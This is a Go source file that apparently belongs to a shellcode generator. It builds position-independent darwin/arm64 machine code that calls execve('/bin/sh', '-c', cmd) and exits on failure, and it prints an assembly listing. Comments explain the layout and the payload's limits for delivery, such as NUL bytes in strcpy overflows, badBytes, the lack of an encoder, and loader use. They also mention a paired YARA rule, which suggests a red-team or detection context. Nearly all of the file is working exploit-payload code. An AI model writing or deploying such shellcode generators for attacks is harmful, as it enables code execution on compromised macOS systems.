package scgen

import (
	"fmt"
	"strings"
)

// darwin/arm64 syscall numbers. Darwin keeps the BSD numbering; on arm64 the
// number goes in x16 and the trap is SVC #0x80. (On x86_64 the same calls need
// the 0x2000000 class bit in rax — a difference that bites anyone porting a
// stub between the two Apple architectures.)
const (
	darwinSysExit   = 1
	darwinSysExecve = 59
)

// darwinARM64Exec builds execve("/bin/sh", {"/bin/sh", "-c", cmd, NULL}, NULL).
//
// WHY A SHELL AND NOT A DIRECT EXEC: running an arbitrary command means parsing
// it into argv, and a stub that does its own word-splitting would disagree with
// the operator's shell about quoting in ways nobody would discover until it
// mattered. Handing the string to /bin/sh -c makes the behaviour exactly what
// the operator sees when they type it. The cost is honest and worth stating: the
// payload spawns a SHELL, which is a loud, well-monitored thing to do, and it
// shows the full command line to anything watching process creation.
//
// The layout is: code, then the three NUL-terminated strings. Every pointer is
// formed with ADR, so there is no absolute address anywhere and the bytes run
// wherever they are mapped.
func darwinARM64Exec(cmd string) (Result, error) {
	if cmd == "" {
		return Result{}, fmt.Errorf("scgen: darwin/arm64 exec needs a command")
	}
	if strings.ContainsRune(cmd, 0) {
		return Result{}, fmt.Errorf("scgen: the command contains a NUL byte; it is embedded as a " +
			"C string, so the payload would silently truncate at that point")
	}

	const (
		// Register use, fixed so the listing below is readable.
		rPath  = 0  // x0: execve arg 1, and argv[0]
		rArgv  = 1  // x1: execve arg 2
		rEnvp  = 2  // x2: execve arg 3
		rDashC = 3  // x3: "-c"
		rCmd   = 4  // x4: the command
		rSys   = 16 // x16: the syscall number
	)

	path := []byte("/bin/sh\x00")
	dashC := []byte("-c\x00")
	cmdB := append([]byte(cmd), 0)

	// 13 instructions, so the string table starts at offset 52. Computed rather
	// than written down: miscounting this is how a stub ends up ADR-ing into its
	// own code and executing a string.
	const nIns = 13
	codeLen := nIns * 4
	offPath := codeLen
	offDashC := offPath + len(path)
	offCmd := offDashC + len(dashC)

	// ADR offsets are relative to the ADR instruction itself, not to the start
	// of the payload — the three instructions sit at 0, 4 and 8.
	var code []byte
	code = emit(code,
		adr(rPath, int32(offPath-0)),
		adr(rDashC, int32(offDashC-4)),
		adr(rCmd, int32(offCmd-8)),
		// 32 bytes of stack for a 4-entry argv. Allocated below SP rather than
		// written above it: anything above SP is fair game for a signal handler.
		subSPImm(32),
		stpSP(rPath, rDashC, 0),
		stpSP(rCmd, regXZR, 16),
		movFromSP(rArgv),
		movzImm(rEnvp, 0),
		movzImm(rSys, darwinSysExecve),
		svcImm(0x80),
		// Only reached if execve FAILED. Exiting with 1 rather than falling
		// through into the string table, which would execute "/bin/sh" as code.
		movzImm(rPath, 1),
		movzImm(rSys, darwinSysExit),
		svcImm(0x80),
	)
	if len(code) != codeLen {
		return Result{}, fmt.Errorf("scgen: emitted %d bytes of code but the string offsets were "+
			"computed for %d — the instruction count and the layout disagree", len(code), codeLen)
	}
	code = append(code, path...)
	code = append(code, dashC...)
	code = append(code, cmdB...)

	listing := []string{
		fmt.Sprintf("adr  x0, +%d            ; x0 = \"/bin/sh\"", offPath),
		fmt.Sprintf("adr  x3, +%d            ; x3 = \"-c\"", offDashC),
		fmt.Sprintf("adr  x4, +%d            ; x4 = the command", offCmd),
		"sub  sp, sp, #32        ; room for a 4-entry argv",
		"stp  x0, x3, [sp]       ; argv[0] = path, argv[1] = \"-c\"",
		"stp  x4, xzr, [sp,#16]  ; argv[2] = cmd,  argv[3] = NULL",
		"mov  x1, sp             ; x1 = argv",
		"mov  x2, #0             ; x2 = envp = NULL",
		fmt.Sprintf("mov  x16, #%d           ; SYS_execve", darwinSysExecve),
		"svc  #0x80",
		"mov  x0, #1             ; only reached if execve failed",
		fmt.Sprintf("mov  x16, #%d            ; SYS_exit", darwinSysExit),
		"svc  #0x80",
		fmt.Sprintf("+%d: \"/bin/sh\"", offPath),
		fmt.Sprintf("+%d: \"-c\"", offDashC),
		fmt.Sprintf("+%d: %q", offCmd, cmd),
	}

	return Result{
		Code:    code,
		Listing: listing,
		RestGaps: []string{
			"IT SPAWNS A SHELL. /bin/sh -c shows the whole command line to anything watching " +
				"process creation, and a shell child is one of the most-monitored events on macOS. " +
				"This is a payload for getting code running, not for staying unnoticed.",
			"NO NULL-FREE FORM. The three embedded strings are NUL-terminated and the MOVZ " +
				"immediates contain zero bytes, so this cannot be delivered down a path that stops " +
				"at a NUL (a strcpy overflow). Ask for badBytes and the offsets are reported; " +
				"nothing rewrites them, because avoiding a byte needs an encoder with a decoder " +
				"stub and there is none here.",
			"NO FORK. execve REPLACES the calling process, so whatever was running is gone. In a " +
				"loader that matters: the loader does not survive to clean up or to report back.",
			"arm64 ONLY. The same payload on darwin/amd64 needs the 0x2000000 syscall class bit " +
				"and a different instruction encoding entirely. It is not generated here, and it " +
				"is not quietly substituted either.",
			"NO ANTI-ANALYSIS. There is no debugger check, no sleep, no string obfuscation. " +
				"\"/bin/sh\" sits in the bytes as plain ASCII, which is exactly what the paired " +
				"YARA rule anchors on.",
		},
	}, nil
}
